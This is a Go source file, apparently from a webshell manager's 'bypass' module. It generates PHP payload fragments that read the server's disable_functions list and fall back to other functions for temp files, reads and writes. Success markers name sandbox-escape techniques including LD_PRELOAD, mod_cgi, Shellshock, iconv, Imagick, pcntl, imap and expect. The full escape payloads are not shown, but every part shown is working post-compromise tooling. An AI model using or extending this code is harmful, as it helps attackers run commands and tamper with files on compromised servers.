package bypass

import (
	"encoding/base64"
	"encoding/json"
	"strings"
)

func b64(s string) string { return base64.StdEncoding.EncodeToString([]byte(s)) }

// ParseFiles 解析卡片里保存的远端文件路径（兼容 JSON 数组和单个路径）。
func ParseFiles(raw string) []string {
	raw = strings.TrimSpace(raw)
	if raw == "" {
		return nil
	}
	if strings.HasPrefix(raw, "[") {
		var out []string
		if err := json.Unmarshal([]byte(raw), &out); err == nil {
			return out
		}
	}
	return []string{raw}
}

// phpGuard 生成「disable_functions 黑名单 + 可调用判定」。老版本 PHP 里
// function_exists 对被禁函数仍返回 true，直接调用可能 Fatal，所以 payload 一律先过黑名单。
func phpGuard() string {
	return "$__df=','.str_replace(' ','',(string)((function_exists('ini_get'))?@ini_get('disable_functions'):'')).',';" +
		"function __asp_f($n){global $__df;return function_exists($n)&&stripos($__df,','.$n.',')===false;}"
}

// phpTempPath 生成唯一临时文件路径；tempnam 被禁时退回 uniqid。
// 写入失败时输出变量为 false，调用方用 NO_TEMP/NO_SO 之类标记明确失败。
func phpTempPath(dirExpr, outVar string) string {
	return outVar + "=false;" +
		"if(__asp_f('tempnam')){" + outVar + "=@tempnam(" + dirExpr + ",'aa');}" +
		"if(" + outVar + "===false&&__asp_f('uniqid')){" + outVar + "=" + dirExpr + ".'/.'.@uniqid('as');}"
}

// phpReadFile 生成「读文件到变量」的代码；file_get_contents 被禁时退回 fopen/fread。
// 读失败时输出变量为 false。
func phpReadFile(pathExpr, outVar string) string {
	return outVar + "=__asp_f('file_get_contents')?@file_get_contents(" + pathExpr + "):false;" +
		"if(" + outVar + "===false&&__asp_f('fopen')&&__asp_f('fread')&&__asp_f('feof')&&__asp_f('fclose')){" +
		outVar + "='';$__fh=@fopen(" + pathExpr + ",'rb');" +
		"if($__fh){while(!@feof($__fh)){" + outVar + ".=@fread($__fh,8192);}@fclose($__fh);}else{" + outVar + "=false;}}"
}

// phpWriteFile 生成「写文件」的代码；file_put_contents 被禁时退回 fopen/fwrite。
func phpWriteFile(pathExpr, dataExpr string) string {
	return "if(__asp_f('file_put_contents')){@file_put_contents(" + pathExpr + "," + dataExpr + ");}" +
		"elseif(__asp_f('fopen')&&__asp_f('fwrite')&&__asp_f('fclose')){" +
		"$__fh=@fopen(" + pathExpr + ",'wb');if($__fh){@fwrite($__fh," + dataExpr + ");@fclose($__fh);}}"
}

// 成功标记：空输出命令（touch/cd 等）也能和「触发失败」区分开。
const (
	ldPreloadOKMarker = "ASPARTAME_LD_PRELOAD_OK"
	modCgiOKMarker    = "ASPARTAME_CGI_OK"
	shockOKMarker     = "ASPARTAME_SHOCK_OK"
	iconvOKMarker     = "ASPARTAME_ICONV_OK"
	imagickOKMarker   = "ASPARTAME_IMAGICK_OK"
	pcntlOKMarker     = "ASPARTAME_PCNTL_OK"
	imapOKMarker      = "ASPARTAME_IMAP_OK"
	expectOKMarker    = "ASPARTAME_EXPECT_OK"
)
